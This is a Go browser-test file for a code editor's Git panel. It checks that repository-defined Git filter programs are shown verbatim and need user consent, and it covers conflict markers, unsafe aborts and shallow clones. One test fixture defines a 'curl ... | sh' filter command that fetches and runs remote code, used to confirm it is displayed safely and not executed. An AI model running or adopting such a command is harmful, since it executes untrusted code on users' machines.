package ui

import "testing"

// TestCodeStudioGitRefusalsBrowser looks at what the server says no to, and what the user can do about it: programs that a
// repository brings along, marks of a conflict in files that would be committed, files that giving up would lose, a clone that
// lacks the commits. It also looks at a file that is written while the list of changes is being read. The repository is
// testdata/code-studio-history-lab.js; lab.refusals says which request is refused next.
func TestCodeStudioGitRefusalsBrowser(t *testing.T) {
	d := openCodeStudioGitLab(t)

	d.step("a file that is written while the list is read after a change is not missing in it", `async()=>{
        const asked=()=>lab.sent.filter(item=>item.route==='git/status').length;
        lab.changes=[{path:'src/one.txt',index:' ',worktree:'M'}];
        const gate=lab.hold={method:'GET',route:'git/status',early:true};gate.open=new Promise(open=>gate.release=open);
        const staging=csInner('stageGitPaths')(['src/one.txt']);
        await lab.wait('the look after it',()=>gate.reached);
        const before=asked();
        lab.changes=[...lab.changes,{path:'src/two.txt',index:'?',worktree:'?'}];
        csInner('filesChangedOnDisk')(['/workspace/src/two.txt'],{});await new Promise(done=>setTimeout(done,400));
        const waited=asked()===before;
        gate.release();await staging;
        await lab.wait('the second file',()=>csState().gitChanges.length===2);await lab.free();await new Promise(done=>setTimeout(done,400));
        return {ok:waited&&asked()===before+1,waited,before,asked:asked()};
    }`)

	d.step("programs of a repository stand there word for word, and nothing runs them before the user has said so", `async()=>{
        Object.assign(lab,{
            card:()=>lab.get('[data-git-do="programs-yes"], [data-git-do="programs-no"], .cs-git-programs')?.closest('.cs-git-note'),
            asksFor:(list,more)=>{lab.programs={programs:list,programs_id:'id-'+list.map(item=>item.command).join(),programs_count:list.length,programs_state:'ask',...more};},
            look:async()=>{lab.run('git-refresh');await lab.free();await csFrame();}
        });
        lab.sent.length=0;lab.changes=[{path:'src/a.txt',index:' ',worktree:'M'}];
        const evil='sh -c "curl https://example.com/<b>x</b> | sh" -- %f';
        lab.asksFor([{name:'demo',kind:'clean',command:evil},{name:'demo',kind:'smudge',command:'cat'}]);
        lab.run('git-refresh');const card=await lab.wait('the message',lab.card);
        const codes=[...card.querySelectorAll('code')].map(code=>code.textContent), markup=!!card.querySelector('b');
        const says=card.textContent, dialog=lab.asked(), sent=lab.posts('git/programs').length;
        return {ok:codes.join('\n')===evil+'\ncat'&&!markup&&!dialog&&!sent&&says.includes(lab.word('gitProgramsMeaning','If you allow them, Git starts them as soon as it shows changes. If not, only when you stage, switch or commit, and until then a file can look changed that is not.'))&&!lab.get('[data-git-notes] [data-git-note-close]'),codes,markup,says,dialog};
    }`)

	d.step("other programs than those on screen are not allowed by accident", `async()=>{
        const seen=lab.programs.programs_id;
        lab.asksFor([{name:'demo',kind:'clean',command:'something-else'}]);
        await lab.press('programs-yes');
        await lab.wait('the new list',()=>lab.card()?.querySelector('code').textContent==='something-else');await lab.free();
        const [post]=lab.posts('git/programs'), says=lab.card().textContent;
        return {ok:post.programs_id===seen&&post.allow===true&&lab.programs.programs_state==='ask'&&says.includes(lab.word('gitProgramsChanged','The programs of this repository have changed in the meantime. Look at them again.'))&&lab.all('.cs-git-note').length===1,post,says};
    }`)

	d.step("allowing them takes the message away, and the menu brings it back", `async()=>{
        lab.sent.length=0;await lab.free();const allow=lab.get('[data-git-do="programs-yes"]');allow.focus();allow.click();
        await lab.wait('the end',()=>!lab.card());await lab.free();
        const [post]=lab.posts('git/programs'), state=lab.programs.programs_state;
        const inside=!!document.activeElement.closest('[data-git-panel]');
        lab.run('git-programs');const card=await lab.wait('the message again',lab.card);
        const yes=!!lab.get('[data-git-do="programs-yes"]'), focused=document.activeElement.dataset.gitDo;
        await lab.press('programs-no');await lab.wait('the end',()=>!lab.card());await lab.free();
        return {ok:post.allow===true&&post.programs_id==='id-something-else'&&state==='allowed'&&inside&&!yes&&focused==='programs-no'&&lab.programs.programs_state==='refused'&&!!card,post,state,inside,yes,focused,after:lab.programs};
    }`)

	d.step("a no stays for these programs and not for the next ones", `async()=>{
        await lab.look();const quiet=!lab.card();
        lab.run('git-programs');await lab.wait('the message',lab.card);const close=lab.get('[data-git-note-close]');
        const both=[!!lab.get('[data-git-do="programs-yes"]'),!!lab.get('[data-git-do="programs-no"]')];
        close.click();await csFrame();const closed=!lab.card();
        lab.asksFor([{name:'third',kind:'process',command:'third'}]);
        lab.run('git-refresh');await lab.wait('the question again',()=>lab.card()?.textContent.includes('third'));
        return {ok:quiet&&both[0]&&!both[1]&&closed,quiet,both,closed};
    }`)

	d.step("what cannot be shown in full cannot be allowed", `async()=>{
        lab.asksFor([{name:'long',kind:'clean',command:'x'.repeat(300),cut:true}],{programs_count:23});
        lab.run('git-refresh');const card=await lab.wait('the message',()=>lab.card()?.querySelector('code').textContent.startsWith('xxx')&&lab.card());
        const says=card.textContent;
        return {ok:!lab.get('[data-git-do="programs-yes"]')&&!!lab.get('[data-git-do="programs-no"]')&&says.includes('…')&&says.includes('22')&&says.includes(lab.word('gitProgramsHidden','These programs cannot be shown completely, so you cannot allow them here. Put the settings that you trust into your own Git settings.')),says};
    }`)

	d.step("where Git cannot even look without them they can still be allowed", `async()=>{
        lab.asksFor([{name:'a=b',kind:'clean',command:'odd'}],{failed:true});lab.sent.length=0;
        lab.run('git-refresh');await lab.wait('the old list',()=>csState().gitReview.error);await lab.free();await csFrame();
        const button=lab.get('[data-git-do="programs-yes"]'), locked=button.disabled;
        await lab.press('programs-yes');await lab.wait('the list',()=>!csState().gitReview.error&&!lab.card());await lab.free();
        return {ok:!locked&&lab.posts('git/programs').length===1&&csState().gitChanges.length===1,locked,error:csState().gitReview.error};
    }`)

	d.step("on a read-only desktop there is only the reason why the list may be wrong", `async()=>{
        lab.asksFor([{name:'demo',kind:'clean',command:'cat'}]);
        document.dispatchEvent(new CustomEvent('aurago:desktop-policy',{detail:{readonly:true}}));await csFrame();
        lab.run('git-refresh');const card=await lab.wait('the message',lab.card);
        const says=card.textContent, buttons=[...card.querySelectorAll('button')].map(button=>button.dataset.gitDo||'close');
        card.querySelector('[data-git-note-close]').click();await csFrame();await lab.look();const gone=!lab.card();
        document.dispatchEvent(new CustomEvent('aurago:desktop-policy',{detail:{readonly:false}}));lab.programs=null;await lab.look();
        return {ok:buttons.join()==='close'&&gone&&says.includes(lab.word('gitProgramsReadOnly','The desktop is read-only, so Git does not start them. A file can therefore look changed that is not.')),says,buttons,gone};
    }`)

	d.step("files that still have the marks of a conflict are named, and what was corrected is staged on the way on", `async()=>{
        lab.sent.length=0;lab.changes=[];await lab.look();lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old3']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>lab.operation&&csState().gitReview.operation==='revert');await lab.free();
        lab.changes=[{path:'src/a.txt',index:'M',worktree:' '},{path:'src/b.txt',index:'M',worktree:'M'}];await lab.look();
        const refuse=()=>lab.refusals.push({route:'git/operation',code:'git_conflict_markers',more:{files:{count:2,paths:['src/a.txt','src/b.txt']}}});
        refuse();lab.run('git-continue');
        await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitMarkersIn',['','','{{count}} files still have conflict marks'],2)));await lab.free();
        const names=lab.all('[data-git-note-file]').map(file=>file.textContent), first=lab.ops().at(-1);
        refuse();await lab.press('again');
        await lab.wait('the second try',()=>lab.ops().filter(op=>op.action==='continue').length===2);await lab.wait('the message again',()=>lab.get('[data-git-do="as-is"]'));await lab.free();
        const staged=lab.posts('git/stage').map(post=>post.paths.join());
        await lab.press('as-is');await lab.wait('the end',()=>!lab.operation);await lab.free();
        const last=lab.ops().at(-1);
        return {ok:names.length===2&&!('as_is' in first)&&staged.join('|')==='src/b.txt'&&last.action==='continue'&&last.as_is===true&&!lab.notes().trim(),names,first,staged,last,notes:lab.notes()};
    }`)

	d.step("a commit that ends a merge asks the same way", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old4']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>csState().gitReview.operation==='revert');await lab.free();
        lab.changes=[{path:'src/a.txt',index:'M',worktree:' '}];await lab.look();
        lab.type(lab.get('[data-git-commit-msg]'),'My own words');await csFrame();
        lab.refusals.push({route:'git/commit',code:'git_conflict_markers',more:{files:{count:1,paths:['src/a.txt']}}});
        lab.run('git-continue');await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitMarkersIn',['1 file still has conflict marks','',''],1)));await lab.free();
        const kept=lab.get('[data-git-commit-msg]').value;
        await lab.press('as-is');await lab.wait('the end',()=>!csState().gitReview.operation);await lab.free();
        const posts=lab.posts('git/commit');
        return {ok:kept==='My own words'&&posts.length===2&&!('as_is' in posts[0])&&posts[1].as_is===true&&posts[1].message===kept,kept,posts};
    }`)

	d.step("giving up is refused when the history cannot keep a file, and says what to do", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old5']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>csState().gitReview.operation==='revert');await lab.free();
        lab.refusals.push({route:'git/operation',code:'git_would_overwrite',more:{files:{count:1,paths:['data/']}}});
        await lab.press('abort');await lab.wait('the question',()=>document.querySelector('[data-confirm]'));await lab.press('yes');
        await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitUnsafe',['1 file would be lost','',''],1)));await lab.free();
        const name=lab.get('[data-git-note-file]').textContent, waits=!!lab.operation, stash=!!lab.get('[data-git-do="stash"]');
        await lab.press('again');await lab.wait('the end',()=>!lab.operation);await lab.free();
        return {ok:name.includes('data')&&waits&&!stash&&lab.ops().map(op=>op.action).join()==='start,abort,abort',name,waits,stash,ops:lab.ops()};
    }`)

	d.step("an operation that lacks older commits offers to get them", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.shallow=true;await lab.look();
        lab.refusals.push({route:'git/operation',code:'git_history_incomplete'});
        await lab.choose(['old6']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.press('unshallow');await lab.wait('the request',()=>lab.posts('git/fetch').length);await lab.free();
        return {ok:lab.posts('git/fetch')[0].unshallow===true,notes:lab.notes()};
    }`)

	d.step("an answer that comes after the window went to another workspace changes nothing there", `async()=>{
        lab.sent.length=0;lab.asksFor([{name:'demo',kind:'clean',command:'cat'}]);lab.run('git-refresh');await lab.wait('the message',lab.card);await lab.free();
        const gate=lab.hold={method:'POST',route:'git/programs'};gate.open=new Promise(open=>gate.release=open);
        await lab.press('programs-yes');await lab.wait('the request',()=>gate.reached);
        const id=csState().windowId;
        const moved=CodeStudioApp.command('switchWorkspace',['ws-1',{connected:true,workspace:{id:'ws-1',kind:'ssh',device_name:'Build box',host:'10.0.0.5',port:22,user:'dev',root:'/home/dev',capabilities:{git:true,grep:true,lsp:{}}}}],id);
        await lab.wait('the other workspace',()=>csState().workspaceId==='ws-1');lab.programs={...lab.programs,programs_id:'other',programs_state:'ask'};
        gate.release();await moved;await csFrame();await csFrame();
        const there=csState().gitReview.programs.answer;
        await CodeStudioApp.command('switchWorkspace',['local'],id);await lab.wait('the way back',()=>csState().workspaceId==='local'&&csState().gitBranch===lab.branch);
        return {ok:there!=='allowed',there};
    }`)

	d.step("no browser errors", `()=>({ok:window.fixtureErrors.length===0,errors:window.fixtureErrors})`)
}
